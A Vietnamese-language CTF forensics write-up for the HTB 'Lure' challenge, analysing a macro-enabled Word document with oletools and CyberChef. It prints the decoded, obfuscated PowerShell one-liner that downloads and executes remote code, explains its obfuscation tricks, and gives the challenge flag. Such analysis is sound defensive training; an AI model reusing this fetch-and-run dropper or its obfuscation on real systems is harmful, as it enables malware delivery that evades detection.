---
title: "Lure"
description: "The finance team received an important looking email containing an attached Word document. Can you take a look and confirm if it&039;s malicious?"
pubDate: 2026-04-02
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file doc tên `UrgentPayment`.
* **Description:** Bộ phận tài chính nhận được một email trông khá quan trọng có đính kèm một file Word. Bạn có thể kiểm tra và xác nhận xem nó có độc hại không?
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### EZ PZ
Đề cho một file `.docm`, dùng `oletools` để phân tích. Đầu tiên mình chạy `oleid` để tìm điểm bất thường trong file này:

![](/images/posts/lure/2026-03-27_01-41.png)

Như bạn thấy, khả năng rất cao có VBA Macro độc hại được nhúng trong tài liệu này. Giờ dùng `olevba` để kiểm tra đoạn VBA:

![](/images/posts/lure/2026-03-27_01-41_1.png)

Bên trong VBA có một chuỗi mã hóa base64, dùng `CyberChef` mình decode ra được script PowerShell mà attacker định chạy trên máy nạn nhân:

![](/images/posts/lure/2026-04-02_13-51.png)

```ps1
pOwErshElL $(-jOiN(($PshOMe[4]),("$PsHoME")[+15],"x");)(iwr $(("{5}{25}{8}{7}{0}{14}{3}{21}{2}{22}{15}{16}{31}{28}{11}{26}{17}{23}{27}{29}{10}{1}{6}{24}{30}{18}{13}{19}{12}{9}{20}{4}"-f "B","U","4","B","%7D","ht","R_d","//ow.ly/HT","p:","T","0","_","N","M","%7","E","f","1T","u","e","5","k","R","h","0","t","w","_","l","Y","C","U")))
```

Bài này khá dễ, kể cả không hiểu kỹ chuyện gì đang xảy ra bạn vẫn lấy được flag, nhưng mình vẫn phân tích qua đoạn script một chút:

* Cụm `($PshOMe[4]),("$PsHoME")[+15],"x"` thực chất là `iex`, vì biến `$PsHome` thường trỏ tới đường dẫn `C:\Windows\System32\WindowsPowerShell\v1.0`, index [4] trong chuỗi là `i`, [+15] chỉ là cách viết khác của [15] tức là `e`. Bạn có thể đọc thêm tại đây: [about_PSModulePath](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath?view=powershell-7.6)
* Argument`-f` là format operator trong PowerShell. Nó định nghĩa một chuỗi chứa các chỉ số rồi map mảng chuỗi vào đúng vị trí index tương ứng. Bạn có thể đọc thêm tại đây: [about_Operators](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_operators?view=powershell-7.6)

Sau một hồi mình decode ra được payload ẩn: `http://ow.ly/HTB7BBk4REfUl_w1Th_Y0UR_d0CuMeNT5%7D`
Trong URL encoding, `7B` và `7D` đại diện cho cặp ngoặc `{}`, vậy là ta có flag nằm ngay trong URL sau khi ghép.

### 3. Solution
1. **Kết quả:** Flag là `HTB{Bk4REfUl_w1Th_Y0UR_d0CuMeNT5}`
